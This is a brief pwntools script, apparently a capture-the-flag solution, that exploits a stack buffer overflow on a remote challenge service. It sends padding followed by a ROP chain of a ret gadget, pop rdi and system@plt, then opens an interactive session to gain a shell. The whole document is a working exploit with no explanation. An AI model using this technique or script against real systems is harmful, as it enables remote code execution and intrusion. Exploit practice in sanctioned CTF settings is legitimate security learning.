from pwn import *


context(log_level = 'debug')

q = remote("node4.anna.nssnode.cn", 27434)

# 0x0000000000400416 : ret
# 0x00000000004005e3 : pop rdi ; ret
# _system	.plt	0000000000400430	00000006			R	.	.	.	.	.	.	T	.	.

payload = b'a' * (0x10 + 0x8) + p64(0x400416) + p64(0x4005e3) + p64(0x400541) + p64(0x400430)

q.sendline(payload)
q.interactive()

